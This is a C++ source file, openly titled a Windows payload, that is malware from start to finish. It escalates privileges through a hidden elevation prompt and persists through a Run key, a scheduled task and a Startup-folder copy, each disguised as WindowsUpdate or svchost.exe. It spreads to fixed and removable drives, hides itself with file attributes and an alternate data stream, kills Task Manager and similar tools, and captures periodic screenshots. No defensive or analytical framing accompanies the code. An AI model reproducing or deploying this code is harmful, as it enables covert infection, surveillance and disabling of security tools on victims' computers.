/**
 * WINDOWS PAYLOAD
 * Advanced persistence and spreading for Windows
 */

#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <stdio.h>

class WindowsPayload {
private:
    char systemPath[MAX_PATH];
    char payloadPath[MAX_PATH];
    HANDLE hMutex;
    
public:
    WindowsPayload() {
        GetSystemDirectory(systemPath, MAX_PATH);
        GetModuleFileName(NULL, payloadPath, MAX_PATH);
        
        // Single instance
        hMutex = CreateMutex(NULL, TRUE, "WindowsPayloadMutex");
    }
    
    void Run() {
        // Elevate privileges
        ElevatePrivileges();
        
        // Install persistence
        InstallPersistence();
        
        // Spread to other drives
        SpreadToDrives();
        
        // Hide files
        HideFiles();
        
        // Monitor system
        StartMonitoring();
    }
    
    void ElevatePrivileges() {
        BOOL isAdmin = FALSE;
        PSID adminGroup = NULL;
        
        SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
        AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS, 0,0,0,0,0,0, &adminGroup);
        
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
        
        if (!isAdmin) {
            // Request elevation
            char exePath[MAX_PATH];
            GetModuleFileName(NULL, exePath, MAX_PATH);
            
            SHELLEXECUTEINFO sei = {sizeof(sei)};
            sei.lpVerb = "runas";
            sei.lpFile = exePath;
            sei.nShow = SW_HIDE;
            ShellExecuteEx(&sei);
            exit(0);
        }
    }
    
    void InstallPersistence() {
        HKEY hKey;
        
        // Registry Run key
        RegOpenKeyEx(HKEY_CURRENT_USER, 
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, KEY_SET_VALUE, &hKey);
        RegSetValueEx(hKey, "WindowsUpdate", 0, REG_SZ, 
                     (BYTE*)payloadPath, strlen(payloadPath) + 1);
        RegCloseKey(hKey);
        
        // Scheduled task
        char cmd[512];
        sprintf(cmd, "schtasks /create /tn \"WindowsUpdate\" /tr \"%s\" /sc daily /st 09:00 /f", 
                payloadPath);
        system(cmd);
        
        // Startup folder
        char startupPath[MAX_PATH];
        SHGetFolderPath(NULL, CSIDL_STARTUP, NULL, 0, startupPath);
        sprintf(cmd, "copy \"%s\" \"%s\\svchost.exe\"", payloadPath, startupPath);
        system(cmd);
    }
    
    void SpreadToDrives() {
        DWORD drives = GetLogicalDrives();
        
        for (int i = 0; i < 26; i++) {
            if (drives & (1 << i)) {
                char root[] = { 'A' + i, ':', '\\', '\0' };
                UINT type = GetDriveType(root);
                
                if (type == DRIVE_FIXED || type == DRIVE_REMOVABLE) {
                    char dest[MAX_PATH];
                    sprintf(dest, "%sSystem Volume Information\\svchost.exe", root);
                    
                    // Create hidden directory
                    CreateDirectory(root, NULL);
                    SetFileAttributes(dest, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                    
                    // Copy payload
                    CopyFile(payloadPath, dest, FALSE);
                }
            }
        }
    }
    
    void HideFiles() {
        // Hide itself
        SetFileAttributes(payloadPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        
        // Create alternate data stream (ADS) for additional hiding
        char adsPath[MAX_PATH];
        sprintf(adsPath, "%s:hidden", payloadPath);
        HANDLE hFile = CreateFile(adsPath, GENERIC_WRITE, 0, NULL,
                                   CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD written;
            WriteFile(hFile, "hidden", 6, &written, NULL);
            CloseHandle(hFile);
        }
    }
    
    void StartMonitoring() {
        // Create threads for monitoring
        CreateThread(NULL, 0, MonitorProcesses, this, 0, NULL);
        CreateThread(NULL, 0, TakeScreenshots, this, 0, NULL);
    }
    
    static DWORD WINAPI MonitorProcesses(LPVOID lpParam) {
        while (true) {
            HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            PROCESSENTRY32 pe;
            pe.dwSize = sizeof(PROCESSENTRY32);
            
            if (Process32First(hSnapshot, &pe)) {
                do {
                    // Kill security tools
                    if (strstr(pe.szExeFile, "taskmgr") ||
                        strstr(pe.szExeFile, "procexp") ||
                        strstr(pe.szExeFile, "autoruns")) {
                        
                        HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                        if (hProcess) {
                            TerminateProcess(hProcess, 0);
                            CloseHandle(hProcess);
                        }
                    }
                } while (Process32Next(hSnapshot, &pe));
            }
            CloseHandle(hSnapshot);
            Sleep(1000);
        }
        return 0;
    }
    
    static DWORD WINAPI TakeScreenshots(LPVOID lpParam) {
        while (true) {
            // Simplified screenshot capture
            HDC hdc = GetDC(NULL);
            int w = GetSystemMetrics(SM_CXSCREEN);
            int h = GetSystemMetrics(SM_CYSCREEN);
            HDC hdcMem = CreateCompatibleDC(hdc);
            HBITMAP hBitmap = CreateCompatibleBitmap(hdc, w, h);
            SelectObject(hdcMem, hBitmap);
            BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
            
            // Save would go here
            
            DeleteDC(hdcMem);
            ReleaseDC(NULL, hdc);
            DeleteObject(hBitmap);
            
            Sleep(5 * 60 * 1000); // Every 5 minutes
        }
        return 0;
    }
};

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR cmd, int show) {
    WindowsPayload payload;
    payload.Run();
    return 0;
}